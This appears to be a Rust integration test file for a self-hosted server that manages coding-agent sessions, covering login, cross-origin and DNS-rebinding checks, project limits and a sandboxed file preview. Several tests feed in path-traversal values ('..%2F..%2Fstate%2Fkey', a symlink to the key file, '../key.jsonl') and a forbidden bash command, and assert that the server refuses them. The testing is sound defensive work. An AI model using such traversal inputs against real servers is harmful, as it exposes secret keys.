// SPDX-License-Identifier: GPL-3.0-or-later
//! The server end to end with the `local` runtime, a stand-in router and a stand-in Pi.

use std::time::Duration;

use axum::http::Request;
use futures_util::{SinkExt, StreamExt};
use http_body_util::BodyExt;
use serde_json::{Value, json};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio_tungstenite::tungstenite::{self, client::IntoClientRequest};
use tower::ServiceExt;

use super::*;

mod complete;
mod history;
mod mail;
mod people;
mod tls;
mod voice;

/// The stand-in router's model list (changed by tests) and the request lines it got.
#[derive(Clone)]
struct FakeRouter {
    models: Arc<std::sync::Mutex<Value>>,
    log: Arc<std::sync::Mutex<Vec<String>>>,
}

/// Answers /models like the llama.cpp router, with one loaded model at first, and 200 to the rest.
async fn fake_router() -> (String, FakeRouter) {
    let state = FakeRouter {
        models: Arc::new(std::sync::Mutex::new(
            json!({"data": [{"id": "tiny", "status": {"value": "loaded", "args": ["--ctx-size", "4096"]}}]}),
        )),
        log: Arc::default(),
    };
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    let st = state.clone();
    tokio::spawn(async move {
        loop {
            let (mut s, _) = l.accept().await.unwrap();
            let st = st.clone();
            tokio::spawn(async move {
                let mut buf = [0u8; 2048];
                let n = s.read(&mut buf).await.unwrap_or(0);
                let req = String::from_utf8_lossy(&buf[..n]).into_owned();
                let first = req.lines().next().unwrap_or("").to_string();
                let body = if first.starts_with("GET /models") {
                    st.models.lock().unwrap().to_string()
                } else {
                    let b = req.split_once("\r\n\r\n").map(|x| x.1).unwrap_or("");
                    st.log.lock().unwrap().push(format!("{first} {b}"));
                    json!({"success": true}).to_string()
                };
                let _ = s
                    .write_all(
                        format!(
                            "HTTP/1.1 200 OK\r\nContent-Length: {}\r\n\r\n{body}",
                            body.len()
                        )
                        .as_bytes(),
                    )
                    .await;
            });
        }
    });
    (format!("http://{addr}"), state)
}

struct Env {
    _dir: tempfile::TempDir,
    app: Arc<App>,
    key: String,
    router: FakeRouter,
}

fn set_account(
    state: &std::path::Path,
    input: impl io::BufRead,
    iterations: u32,
) -> io::Result<()> {
    on_accounts(&Command::SetAccount, state, input, iterations)
}

async fn env() -> Env {
    env_with(&[]).await
}

/// `more`: further options of the server.
async fn env_with(more: &[&str]) -> Env {
    let dir = tempfile::tempdir().unwrap();
    // A stand-in Pi: answers each command with a response carrying it, and says where it runs
    // and with which options;
    // a prompt starts a run, an abort ends it.
    let fake_pi = dir.path().join("fake-pi.sh");
    std::fs::write(
        &fake_pi,
        "printf '{\"type\":\"hello\",\"cwd\":\"%s\",\"agent\":\"%s\",\"args\":\"%s\"}\\n' \"$PWD\" \"$PI_CODING_AGENT_DIR\" \"$*\"\n\
         while IFS= read -r line; do printf '{\"type\":\"response\",\"got\":%s}\\n' \"$line\"\n\
         case $line in *'\"type\":\"prompt\"'*) echo '{\"type\":\"agent_start\"}' ;; *'\"type\":\"abort\"'*) echo '{\"type\":\"agent_settled\"}' ;; esac; done\n",
    )
    .unwrap();
    let (router_url, router) = fake_router().await;
    let router_arg = router_url.clone();
    let pi = format!("sh {}", fake_pi.display());
    let mut words: Vec<String> = [
        "llm-box-web",
        "--runtime",
        "local",
        "--projects",
        dir.path().join("projects").to_str().unwrap(),
        "--state",
        dir.path().join("state").to_str().unwrap(),
        "--router",
        &router_arg,
        "--pi",
        &pi,
        // Not the machine's own files.
        "--people",
        dir.path().join("people").to_str().unwrap(),
        "--names",
        dir.path().join("names").to_str().unwrap(),
        "--permissions",
        dir.path().join("permissions").to_str().unwrap(),
        "--addresses-status",
        dir.path().join("addresses-status").to_str().unwrap(),
        "--newer-models",
        dir.path().join("newer.json").to_str().unwrap(),
        // Not the machine's own file either: absent, so the online search is not installed
        // until a test writes it. The search side is a socket of the test.
        "--search-file",
        dir.path().join("search").to_str().unwrap(),
        "--search-socket",
        dir.path().join("reader.sock").to_str().unwrap(),
    ]
    .map(String::from)
    .to_vec();
    words.extend(more.iter().map(|m| m.to_string()));
    let args = Args::parse_from(words);
    let app = Arc::new(build_app(&args).await.unwrap());
    let key = std::fs::read_to_string(dir.path().join("state/key"))
        .unwrap()
        .trim()
        .to_string();
    Env {
        _dir: dir,
        router,
        app,
        key,
    }
}

async fn call(app: &Arc<App>, req: Request<Body>) -> (StatusCode, HeaderMap, String) {
    let r = routes(app.clone()).oneshot(req).await.unwrap();
    let status = r.status();
    let headers = r.headers().clone();
    let body = r.into_body().collect().await.unwrap().to_bytes();
    (status, headers, String::from_utf8_lossy(&body).into_owned())
}

fn get(uri: &str, key: Option<&str>) -> Request<Body> {
    let mut b = Request::get(uri);
    if let Some(k) = key {
        b = b.header("authorization", format!("Bearer {k}"));
    }
    b.body(Body::empty()).unwrap()
}

fn send_json(method: &str, uri: &str, key: &str, body: Value) -> Request<Body> {
    Request::builder()
        .method(method)
        .uri(uri)
        .header("authorization", format!("Bearer {key}"))
        .header("content-type", "application/json")
        .body(Body::from(body.to_string()))
        .unwrap()
}

#[tokio::test]
async fn login_sets_a_cookie_that_opens_the_api() {
    let e = env().await;
    let (s, h, _) = call(&e.app, get("/", None)).await;
    assert_eq!(s, StatusCode::SEE_OTHER);
    assert_eq!(h["location"], "/login");
    assert_eq!(
        call(&e.app, get("/api/projects", None)).await.0,
        StatusCode::UNAUTHORIZED
    );
    assert_eq!(
        call(&e.app, get("/api/projects", Some("wrong"))).await.0,
        StatusCode::UNAUTHORIZED
    );

    let form = |name: &str, password: &str| {
        Request::post("/login")
            .header("content-type", "application/x-www-form-urlencoded")
            .body(Body::from(format!("name={name}&password={password}")))
            .unwrap()
    };
    let (_, h, _) = call(&e.app, form("team", "secret-pass")).await;
    assert_eq!(h["location"], "/login?none=1", "no account set yet");
    set_account(&e.app.store.state, "team\nsecret-pass\n".as_bytes(), 1000).unwrap();
    for (name, password) in [("team", "nope-nope"), ("other", "secret-pass")] {
        let (_, h, _) = call(&e.app, form(name, password)).await;
        assert_eq!(h["location"], "/login?bad=1");
    }
    let (_, h, _) = call(&e.app, form(&e.key, "")).await;
    assert_eq!(h["location"], "/login?bad=1", "the key is no password");
    let (_, h, _) = call(&e.app, form("team", "secret-pass")).await;
    assert_eq!(h["location"], "/");
    let cookie = h["set-cookie"].to_str().unwrap();
    assert!(cookie.contains("HttpOnly") && cookie.contains("SameSite=Strict"));
    assert!(!cookie.contains(&e.key), "the cookie is not the key itself");
    let pair = cookie.split(';').next().unwrap().to_string();
    let req = Request::get("/api/projects")
        .header("cookie", pair.clone())
        .body(Body::empty())
        .unwrap();
    assert_eq!(call(&e.app, req).await.0, StatusCode::OK);
    let req = Request::get("/")
        .header("cookie", pair.clone())
        .body(Body::empty())
        .unwrap();
    let (s, _, body) = call(&e.app, req).await;
    assert_eq!(s, StatusCode::OK);
    assert!(body.contains("/static/app.js"));

    // Another site cannot use the cookie through the browser.
    let req = Request::post("/api/projects")
        .header("cookie", pair.clone())
        .header("origin", "http://evil.example")
        .header("host", "127.0.0.1:9932")
        .header("content-type", "application/json")
        .body(Body::from(r#"{"name":"x"}"#))
        .unwrap();
    assert_eq!(call(&e.app, req).await.0, StatusCode::FORBIDDEN);
    // The page on the local network, through port 80: the browser sends no port.
    let req = Request::post("/api/projects")
        .header("cookie", pair.clone())
        .header("origin", "http://192.168.1.50")
        .header("host", "192.168.1.50")
        .header("content-type", "application/json")
        .body(Body::from(r#"{"name":"x"}"#))
        .unwrap();
    assert_eq!(call(&e.app, req).await.0, StatusCode::CREATED);

    // A new password signs everyone out.
    set_account(&e.app.store.state, "team\nanother-pass\n".as_bytes(), 1000).unwrap();
    let req = Request::get("/api/projects")
        .header("cookie", pair)
        .body(Body::empty())
        .unwrap();
    assert_eq!(call(&e.app, req).await.0, StatusCode::UNAUTHORIZED);
}

/// DNS rebinding: a hostile site's name that leads to the box gets nothing, not even the
/// sign-in page, whatever else the request carries.
#[tokio::test]
async fn a_name_that_is_not_the_box_s_is_refused() {
    let e = env().await;
    let ask = |method: &str, uri: &str, host: &str| {
        Request::builder()
            .method(method)
            .uri(uri)
            .header("host", host)
            .header("origin", format!("http://{host}"))
            .header("authorization", format!("Bearer {}", e.key))
            .body(Body::empty())
            .unwrap()
    };
    for (method, uri) in [
        ("GET", "/"),
        ("GET", "/login"),
        ("POST", "/login"),
        ("GET", "/static/app.js"),
        ("GET", "/api/projects"),
        ("GET", "/api/chat/agent"),
        ("GET", "/view/x/y/z"),
        ("GET", "/nothing-here"),
    ] {
        let (s, _, body) = call(&e.app, ask(method, uri, "evil.example:9932")).await;
        assert_eq!(s, StatusCode::FORBIDDEN, "{method} {uri}");
        assert!(body.contains("'evil.example:9932'"), "{body}");
    }
    for host in ["127.0.0.1:9932", "192.168.1.50", "localhost:19932"] {
        let (s, _, _) = call(&e.app, ask("GET", "/api/projects", host)).await;
        assert_eq!(s, StatusCode::OK, "{host}");
    }
    // Root allows a name: no restart needed.
    std::fs::write(e._dir.path().join("names"), "evil.example\n").unwrap();
    let (s, _, _) = call(&e.app, ask("GET", "/login", "evil.example:9932")).await;
    assert_eq!(s, StatusCode::OK);
}

#[tokio::test]
async fn wrong_passwords_are_slowed_down() {
    let mut e = env().await;
    Arc::get_mut(&mut e.app).unwrap().login_delay = Duration::from_millis(300);
    set_account(&e.app.store.state, "team\nsecret-pass\n".as_bytes(), 1000).unwrap();
    let bad = || {
        Request::post("/login")
            .header("content-type", "application/x-www-form-urlencoded")
            .body(Body::from("name=team&password=guess-guess"))
            .unwrap()
    };
    let start = std::time::Instant::now();
    let (a, b) = tokio::join!(call(&e.app, bad()), call(&e.app, bad()));
    assert_eq!(
        (a.1["location"].clone(), b.1["location"].clone()),
        (
            "/login?bad=1".parse().unwrap(),
            "/login?bad=1".parse().unwrap()
        )
    );
    assert!(
        start.elapsed() >= Duration::from_millis(600),
        "two guesses at once wait for each other"
    );
}

#[test]
fn set_account_refuses_a_short_password_and_keeps_the_old_account() {
    let dir = tempfile::tempdir().unwrap();
    set_account(dir.path(), "team\nsecret-pass\n".as_bytes(), 1000).unwrap();
    let before = std::fs::read_to_string(dir.path().join("account")).unwrap();
    let e = set_account(dir.path(), "team\nshort\n".as_bytes(), 1000).unwrap_err();
    assert_eq!(e.kind(), io::ErrorKind::InvalidInput);
    assert!(set_account(dir.path(), "team\n".as_bytes(), 1000).is_err());
    assert_eq!(
        std::fs::read_to_string(dir.path().join("account")).unwrap(),
        before
    );
}

#[tokio::test]
async fn static_files_are_served_with_their_type() {
    let e = env().await;
    // The page asks for it in its <head>: without it a kept dark look shows light first.
    assert!(include_str!("../static/index.html").contains("/static/theme.js"));
    assert_eq!(
        call(&e.app, get("/static/theme.js", None)).await.0,
        StatusCode::OK
    );
    let (s, h, _) = call(&e.app, get("/static/app.js", None)).await;
    assert_eq!(s, StatusCode::OK);
    assert!(
        h["content-type"]
            .to_str()
            .unwrap()
            .starts_with("text/javascript")
    );
    assert_eq!(
        call(&e.app, get("/static/nope.js", None)).await.0,
        StatusCode::NOT_FOUND
    );
    assert_eq!(call(&e.app, get("/login", None)).await.0, StatusCode::OK);
}

#[tokio::test]
async fn projects_are_created_listed_and_changed() {
    let e = env().await;
    let (s, _, body) = call(
        &e.app,
        send_json(
            "POST",
            "/api/projects",
            &e.key,
            json!({"name": "site", "internet": true}),
        ),
    )
    .await;
    assert_eq!(s, StatusCode::CREATED, "{body}");
    let (s, _, body) = call(
        &e.app,
        send_json("POST", "/api/projects", &e.key, json!({"name": "site"})),
    )
    .await;
    assert_eq!(s, StatusCode::CONFLICT);
    assert!(!body.is_empty());
    let (s, _, _) = call(
        &e.app,
        send_json("POST", "/api/projects", &e.key, json!({"name": "Bad Name"})),
    )
    .await;
    assert_eq!(s, StatusCode::BAD_REQUEST);

    let (_, _, body) = call(&e.app, get("/api/projects", Some(&e.key))).await;
    let list: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(
        list,
        json!([{"name": "site", "internet": true, "limits": null, "own_limits": {}, "limits_in_force": null, "limits_refused": false, "addresses": [], "addresses_refused": null, "running": true, "mine": true, "owner": null, "shared": []}]),
        "without containers there are no limits"
    );

    let (s, _, body) = call(
        &e.app,
        send_json(
            "PATCH",
            "/api/projects/site",
            &e.key,
            json!({"internet": false}),
        ),
    )
    .await;
    assert_eq!(s, StatusCode::OK);
    assert_eq!(
        serde_json::from_str::<Value>(&body).unwrap()["internet"],
        false
    );
    let (s, _, _) = call(
        &e.app,
        send_json(
            "PATCH",
            "/api/projects/nope",
            &e.key,
            json!({"internet": false}),
        ),
    )
    .await;
    assert_eq!(s, StatusCode::NOT_FOUND);
}

#[tokio::test]
async fn a_project_s_limits_are_checked_and_kept() {
    let e = env().await;
    e.app.store.create("site", Settings::default()).unwrap();
    let patch = |body: Value| send_json("PATCH", "/api/projects/site", &e.key, body);
    let cores = e.app.machine.cpus;

    let (s, _, body) = call(
        &e.app,
        patch(json!({"limits": {"memory_mb": 1024, "cpus": 1}})),
    )
    .await;
    assert_eq!(s, StatusCode::OK, "{body}");
    let p: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(p["own_limits"], json!({"memory_mb": 1024, "cpus": 1}));
    assert_eq!(p["internet"], false, "what is not sent stays");
    let saved = e.app.store.settings("site").limits;
    assert_eq!(
        (saved.memory_mb, saved.cpus, saved.pids),
        (Some(1024), Some(1), None)
    );

    // The page's Internet switch sends only that: the limits stay.
    let (s, _, body) = call(&e.app, patch(json!({"internet": true}))).await;
    assert_eq!(s, StatusCode::OK, "{body}");
    let now = e.app.store.settings("site");
    assert!(now.internet);
    assert_eq!(now.limits, saved);

    for (bad, word) in [
        (json!({"limits": {"memory_mb": 100}}), "memory_mb"),
        (
            json!({"limits": {"memory_mb": 1_000_000_000_000u64}}),
            "memory_mb",
        ),
        (json!({"limits": {"cpus": 0}}), "cpus"),
        (json!({"limits": {"cpus": cores + 1}}), "cpus"),
        (json!({"limits": {"pids": 5}}), "pids"),
    ] {
        let (s, _, body) = call(&e.app, patch(bad.clone())).await;
        assert_eq!(s, StatusCode::BAD_REQUEST, "{bad}");
        assert!(body.starts_with(&format!("limits: {word} is ")), "{body}");
    }
    for bad in [
        json!({"limits": {"memory": 2048}}),
        json!({"limits": {"cpus": 1.5}}),
        json!({"limits": {"pids": "many"}}),
        json!({"limits": 4}),
    ] {
        let (s, _, _) = call(&e.app, patch(bad.clone())).await;
        assert!(s.is_client_error(), "{bad}: {s}");
    }
    assert_eq!(
        e.app.store.settings("site"),
        now,
        "a refused request changes nothing"
    );

    // {} gives the limits back to the machine.
    let (s, _, body) = call(&e.app, patch(json!({"limits": {}}))).await;
    assert_eq!(s, StatusCode::OK, "{body}");
    assert!(e.app.store.settings("site").limits.is_empty());
    assert!(e.app.store.settings("site").internet);
}

#[tokio::test]
async fn a_project_is_created_with_its_limits_and_internet() {
    let e = env().await;
    let post = |body: Value| send_json("POST", "/api/projects", &e.key, body);
    let (s, _, body) = call(
        &e.app,
        post(json!({"name": "site", "internet": true, "limits": {"memory_mb": 1024, "pids": 100}})),
    )
    .await;
    assert_eq!(s, StatusCode::CREATED, "{body}");
    let p: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(p["own_limits"], json!({"memory_mb": 1024, "pids": 100}));
    let saved = e.app.store.settings("site");
    assert!(saved.internet);
    assert_eq!(
        (saved.limits.memory_mb, saved.limits.cpus, saved.limits.pids),
        (Some(1024), None, Some(100))
    );

    // The same checks as when a project is changed, and no project is left behind.
    for (bad, word) in [
        (json!({"limits": {"memory_mb": 100}}), "memory_mb"),
        (json!({"limits": {"cpus": 0}}), "cpus"),
        (json!({"limits": {"pids": 40000}}), "pids"),
    ] {
        let mut body = bad.clone();
        body["name"] = json!("other");
        let (s, _, answer) = call(&e.app, post(body)).await;
        assert_eq!(s, StatusCode::BAD_REQUEST, "{bad}");
        assert!(
            answer.starts_with(&format!("limits: {word} is ")),
            "{answer}"
        );
    }
    for bad in [
        json!({"name": "other", "limits": {"memory": 2048}}),
        json!({"name": "other", "limits": 4}),
    ] {
        let (s, _, _) = call(&e.app, post(bad.clone())).await;
        assert!(s.is_client_error(), "{bad}: {s}");
    }
    assert_eq!(e.app.store.list().unwrap(), ["site"]);

    // Without limits, or with {}: the machine's.
    let (s, _, _) = call(&e.app, post(json!({"name": "plain", "limits": {}}))).await;
    assert_eq!(s, StatusCode::CREATED);
    assert!(e.app.store.settings("plain").limits.is_empty());
}

#[tokio::test]
async fn the_page_is_told_the_range_and_the_defaults_of_the_limits() {
    let e = env().await;
    let (s, _, _) = call(&e.app, get("/api/limits", None)).await;
    assert_eq!(s, StatusCode::UNAUTHORIZED);
    let (s, _, body) = call(&e.app, get("/api/limits", Some(&e.key))).await;
    assert_eq!(s, StatusCode::OK, "{body}");
    let l: Value = serde_json::from_str(&body).unwrap();
    let m = e.app.machine;
    let d = m.defaults();
    assert_eq!(
        l,
        json!({
            // The tests run without containers.
            "applies": false,
            "machine": {"memory_mb": m.memory_mb, "cpus": m.cpus},
            "min": {"memory_mb": 512, "cpus": 1, "pids": 64},
            "max": {"memory_mb": m.memory_mb, "cpus": m.cpus, "pids": 32768},
            "defaults": {"memory_mb": d.memory_mb, "cpus": d.cpus, "pids": d.pids},
            "enforced": {"memory_mb": false, "cpus": false, "pids": false},
        })
    );
    // What it names as the range is what a request is checked against.
    for limits in [l["min"].clone(), l["max"].clone(), l["defaults"].clone()] {
        assert!(m.validate(&serde_json::from_value(limits).unwrap()).is_ok());
    }
}

#[tokio::test]
async fn models_come_from_the_router() {
    let e = env().await;
    let (s, _, body) = call(&e.app, get("/api/models", Some(&e.key))).await;
    assert_eq!(s, StatusCode::OK);
    assert_eq!(
        serde_json::from_str::<Value>(&body).unwrap(),
        json!([{"id": "tiny", "loaded": true, "status": "loaded", "context": 4096, "compact_at": 3072, "chat_only": false}])
    );
}

#[tokio::test]
async fn a_newer_version_of_a_model_is_told() {
    let e = env().await;
    let newer = async || {
        let (s, _, body) = call(&e.app, get("/api/models", Some(&e.key))).await;
        assert_eq!(s, StatusCode::OK);
        serde_json::from_str::<Value>(&body).unwrap()[0]["newer"].clone()
    };
    let file = e._dir.path().join("newer.json");
    std::fs::write(&file, r#"{"checked":1,"newer":{"other":5}}"#).unwrap();
    assert_eq!(newer().await, Value::Null);
    std::fs::write(&file, r#"{"checked":1,"newer":{"tiny":25096552544}}"#).unwrap();
    assert_eq!(newer().await, json!(25096552544u64));
    std::fs::write(&file, "half a fi").unwrap();
    assert_eq!(newer().await, Value::Null);
    // "tiny" is loaded: what the check said of it before is over.
    std::fs::write(&file, r#"{"checked":1,"newer":{},"absent":["tiny"]}"#).unwrap();
    let (_, _, body) = call(&e.app, get("/api/models", Some(&e.key))).await;
    assert!(!body.contains("absent"), "{body}");
}

#[tokio::test]
async fn files_and_the_preview_view() {
    let e = env().await;
    e.app.store.create("site", Settings::default()).unwrap();
    let dir = e.app.store.project_dir("site").unwrap();
    std::fs::create_dir(dir.join("app")).unwrap();
    std::fs::write(dir.join("app/index.html"), "<h1>hi</h1>").unwrap();
    std::fs::write(dir.join("app/style.css"), "h1{}").unwrap();
    std::os::unix::fs::symlink(e.app.store.state.join("key"), dir.join("key-link")).unwrap();

    let (_, _, body) = call(
        &e.app,
        get("/api/projects/site/files?path=app", Some(&e.key)),
    )
    .await;
    let v: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(v["path"], "app");
    assert_eq!(v["entries"][0]["name"], "index.html");

    let (_, _, body) = call(&e.app, get("/api/projects/site/view", Some(&e.key))).await;
    let base = serde_json::from_str::<Value>(&body).unwrap()["base"]
        .as_str()
        .unwrap()
        .to_string();
    assert!(base.starts_with("/view/") && base.ends_with("/site/"));

    // No cookie needed: the token in the path is enough.
    let (s, h, body) = call(&e.app, get(&format!("{base}app/"), None)).await;
    assert_eq!(s, StatusCode::OK);
    assert_eq!(body, "<h1>hi</h1>");
    assert!(
        h["content-security-policy"]
            .to_str()
            .unwrap()
            .starts_with("sandbox allow-scripts")
    );
    assert!(
        !h["content-security-policy"]
            .to_str()
            .unwrap()
            .contains("allow-same-origin")
    );
    assert_eq!(h["referrer-policy"], "no-referrer");
    let (s, h, _) = call(&e.app, get(&format!("{base}app/style.css?_=123"), None)).await;
    assert_eq!(s, StatusCode::OK);
    // The page's origin is its own, so its modules, data and textures need this to load.
    assert_eq!(h["access-control-allow-origin"], "*");
    assert!(h["content-type"].to_str().unwrap().starts_with("text/css"));

    assert_eq!(
        call(&e.app, get(&format!("{base}key-link"), None)).await.0,
        StatusCode::NOT_FOUND
    );
    assert_eq!(
        call(&e.app, get(&format!("{base}..%2F..%2Fstate%2Fkey"), None))
            .await
            .0,
        StatusCode::NOT_FOUND
    );
    // Only the preview's files: the API stays closed to other sites.
    let (_, h, _) = call(&e.app, get("/api/projects/site/view", Some(&e.key))).await;
    assert!(h.get("access-control-allow-origin").is_none());
    let wrong = base.replacen("/view/", "/view/0", 1);
    assert_eq!(
        call(&e.app, get(&format!("{wrong}app/"), None)).await.0,
        StatusCode::NOT_FOUND
    );
    e.app.store.create("other", Settings::default()).unwrap();
    let cross = base.replace("/site/", "/other/");
    assert_eq!(
        call(&e.app, get(&cross, None)).await.0,
        StatusCode::NOT_FOUND,
        "a token opens one project only"
    );
}

async fn serve(app: Arc<App>) -> String {
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = l.local_addr().unwrap();
    tokio::spawn(axum::serve(l, routes(app)).into_future());
    addr.to_string()
}

type Ws =
    tokio_tungstenite::WebSocketStream<tokio_tungstenite::MaybeTlsStream<tokio::net::TcpStream>>;

async fn ws(addr: &str, path: &str, key: &str) -> Ws {
    let mut req = format!("ws://{addr}{path}").into_client_request().unwrap();
    req.headers_mut()
        .insert("authorization", format!("Bearer {key}").parse().unwrap());
    tokio_tungstenite::connect_async(req).await.unwrap().0
}

async fn next_text(s: &mut Ws, pred: impl Fn(&Value) -> bool) -> Value {
    tokio::time::timeout(Duration::from_secs(10), async {
        loop {
            match s.next().await.expect("socket open").unwrap() {
                tungstenite::Message::Text(t) => {
                    let v: Value = serde_json::from_str(&t).unwrap();
                    if pred(&v) {
                        return v;
                    }
                }
                _ => continue,
            }
        }
    })
    .await
    .expect("expected record in time")
}

#[tokio::test]
async fn agent_socket_relays_allowed_commands_to_one_shared_pi() {
    let e = env().await;
    e.app.store.create("site", Settings::default()).unwrap();
    let addr = serve(e.app.clone()).await;
    let mut a = ws(&addr, "/api/projects/site/agent", &e.key).await;
    let hello = next_text(&mut a, |v| v["type"] == "hello").await;
    assert!(hello["cwd"].as_str().unwrap().ends_with("/projects/site"));
    assert!(
        hello["agent"]
            .as_str()
            .unwrap()
            .ends_with("/state/projects/site/pi-agent")
    );

    let agent_dir = e.app.store.agent_dir("site");
    let models: Value =
        serde_json::from_slice(&std::fs::read(agent_dir.join("models.json")).unwrap()).unwrap();
    assert_eq!(models["providers"]["llm-box"]["models"][0]["id"], "tiny");
    let settings = std::fs::read_to_string(agent_dir.join("settings.json")).unwrap();
    assert!(settings.contains("\"defaultModel\": \"tiny\""));

    // A second page shares the same Pi and sees the first page's answers.
    let mut b = ws(&addr, "/api/projects/site/agent", &e.key).await;
    a.send(tungstenite::Message::Text(
        r#"{"id":"c1-1","type":"prompt","message":"hi"}"#.into(),
    ))
    .await
    .unwrap();
    let got = next_text(&mut a, |v| v["got"]["id"] == "c1-1").await;
    assert_eq!(got["got"]["id"], "c1-1");
    assert_eq!(
        next_text(&mut b, |v| v["got"]["id"] == "c1-1").await["got"]["message"],
        "hi"
    );

    a.send(tungstenite::Message::Text(
        r#"{"id":"c1-t","type":"set_thinking_level","level":"medium"}"#.into(),
    ))
    .await
    .unwrap();
    let got = next_text(&mut a, |v| v["got"]["id"] == "c1-t").await;
    assert_eq!(got["got"]["level"], "medium");

    a.send(tungstenite::Message::Text(
        r#"{"id":"c1-2","type":"bash","command":"id"}"#.into(),
    ))
    .await
    .unwrap();
    let refused = next_text(&mut a, |v| v["type"] == "response" && v["success"] == false).await;
    assert_eq!(refused["success"], false);
    assert!(refused["error"].as_str().unwrap().contains("not allowed"));

    // Stopping the project stops Pi; the pages are told.
    let (s, _, _) = call(
        &e.app,
        Request::post("/api/projects/site/stop")
            .header("authorization", format!("Bearer {}", e.key))
            .body(Body::empty())
            .unwrap(),
    )
    .await;
    assert_eq!(s, StatusCode::OK);
    let st = next_text(&mut a, |v| {
        v["type"] == "llmbox_status" && v["pi"] == "exited"
    })
    .await;
    assert_eq!(st["detail"], "project stopped");
    assert_closed(&mut a).await;

    // The internet switch restarts Pi: the page is told why, its socket closes, and the page
    // reconnecting gets a new Pi.
    let mut a = ws(&addr, "/api/projects/site/agent", &e.key).await;
    next_text(&mut a, |v| v["type"] == "hello").await;
    let (s, _, _) = call(
        &e.app,
        send_json(
            "PATCH",
            "/api/projects/site",
            &e.key,
            json!({"internet": true}),
        ),
    )
    .await;
    assert_eq!(s, StatusCode::OK);
    let st = next_text(&mut a, |v| {
        v["type"] == "llmbox_status" && v["pi"] == "exited"
    })
    .await;
    assert_eq!(st["detail"], "internet turned on, restarting");
    assert_closed(&mut a).await;
    let mut a = ws(&addr, "/api/projects/site/agent", &e.key).await;
    next_text(&mut a, |v| v["type"] == "hello").await;
}

async fn say(s: &mut Ws, text: &str) {
    s.send(tungstenite::Message::Text(text.into()))
        .await
        .unwrap();
}

/// A conversation at work keeps its Pi; another conversation of the project gets one of its own.
#[tokio::test]
async fn a_second_conversation_works_beside_one_at_work() {
    let e = env().await;
    e.app.store.create("site", Settings::default()).unwrap();
    let addr = serve(e.app.clone()).await;
    let mut a = ws(&addr, "/api/projects/site/agent", &e.key).await;
    next_text(&mut a, |v| v["type"] == "hello").await;
    say(
        &mut a,
        r#"{"id":"a-1","type":"prompt","message":"long work"}"#,
    )
    .await;
    next_text(&mut a, |v| v["type"] == "agent_start").await;

    // The first Pi works and is looked at: a new conversation starts a second Pi.
    let mut b = ws(&addr, "/api/projects/site/agent?chat=new", &e.key).await;
    next_text(&mut b, |v| v["type"] == "hello").await;
    assert_eq!(e.app.agents.all().len(), 2);
    say(
        &mut b,
        r#"{"id":"b-1","type":"prompt","message":"other work"}"#,
    )
    .await;
    assert_eq!(
        next_text(&mut b, |v| v["got"]["id"] == "b-1").await["got"]["message"],
        "other work"
    );
    next_text(&mut b, |v| v["type"] == "agent_start").await;
    // Two conversations at work are one busy project.
    let (_, _, body) = call(&e.app, get("/api/model", Some(&e.key))).await;
    let model: Value = serde_json::from_str(&body).unwrap();
    assert_eq!(model["busy"], json!(["site"]));

    // A third conversation opens, but two are at work, the most at a time: its message is
    // refused, with its id, and its Pi stays idle. A message to one that works is taken.
    let mut c = ws(&addr, "/api/projects/site/agent?chat=new", &e.key).await;
    next_text(&mut c, |v| v["type"] == "hello").await;
    assert_eq!(e.app.agents.all().len(), 3);
    say(&mut c, r#"{"id":"c-1","type":"prompt","message":"third"}"#).await;
    let no = next_text(&mut c, |v| v["id"] == "c-1").await;
    assert_eq!(
        (&no["type"], &no["success"]),
        (&json!("response"), &json!(false))
    );
    assert!(
        no["error"]
            .as_str()
            .unwrap()
            .starts_with("2 conversations of this project are already working"),
        "{no}"
    );
    say(
        &mut b,
        r#"{"id":"b-2","type":"prompt","message":"more","streamingBehavior":"followUp"}"#,
    )
    .await;
    next_text(&mut b, |v| v["got"]["id"] == "b-2").await;

    // The first one is stopped: the third may work now.
    say(&mut a, r#"{"id":"a-2","type":"abort"}"#).await;
    next_text(&mut a, |v| v["type"] == "agent_settled").await;
    say(&mut c, r#"{"id":"c-2","type":"prompt","message":"third"}"#).await;
    next_text(&mut c, |v| v["got"]["id"] == "c-2").await;
    next_text(&mut c, |v| v["type"] == "agent_start").await;

    // The page of the first goes to a new conversation on its socket: nobody else looks at
    // its idle Pi, which takes it, without a fourth Pi.
    say(&mut a, r#"{"id":"a-3","type":"llmbox_open","chat":"new"}"#).await;
    let opened = next_text(&mut a, |v| v["type"] == "llmbox_opened").await;
    assert_eq!(
        (&opened["id"], &opened["chat"]),
        (&json!("a-3"), &json!("new"))
    );
    let chats = next_text(&mut a, |v| v["type"] == "llmbox_chats").await;
    assert_eq!(chats["max_working"], 2);
    let took = next_text(&mut a, |v| v["got"]["type"] == "new_session").await;
    assert_eq!(took["got"]["id"], "llmbox-switch");
    assert_eq!(e.app.agents.all().len(), 3);

    // Not a file of the sessions folder: refused, the socket stays on its agent.
    say(
        &mut a,
        r#"{"id":"a-4","type":"llmbox_open","chat":"../key.jsonl"}"#,
    )
    .await;
    let no = next_text(&mut a, |v| v["type"] == "llmbox_refused").await;
    assert_eq!(no["id"], "a-4");
    say(&mut a, r#"{"id":"a-5","type":"get_state"}"#).await;
    next_text(&mut a, |v| v["got"]["id"] == "a-5").await;

    // A fourth Pi (the pages of b and c work, a's is looked at), and no fifth: the page that
    // asks at its start is on no agent, and is told so once.
    let mut d = ws(&addr, "/api/projects/site/agent?chat=new", &e.key).await;
    next_text(&mut d, |v| v["type"] == "hello").await;
    assert_eq!(e.app.agents.all().len(), 4);
    let mut f = ws(&addr, "/api/projects/site/agent?chat=new", &e.key).await;
    let no = next_text(&mut f, |v| v["type"] == "llmbox_refused").await;
    assert!(
        no["detail"]
            .as_str()
            .unwrap()
            .starts_with("4 conversations")
    );
    assert!(no.get("id").is_none());
    say(&mut f, r#"{"id":"f-1","type":"get_state"}"#).await;
    let no = next_text(&mut f, |v| v["id"] == "f-1").await;
    assert_eq!(
        (&no["type"], &no["success"]),
        (&json!("response"), &json!(false))
    );
    assert_eq!(e.app.agents.all().len(), 4);

    // Left by its page, an idle Pi stays as the spare one; a second spare one goes.
    a.close(None).await.unwrap();
    d.close(None).await.unwrap();
    tokio::time::sleep(Duration::from_millis(300)).await;
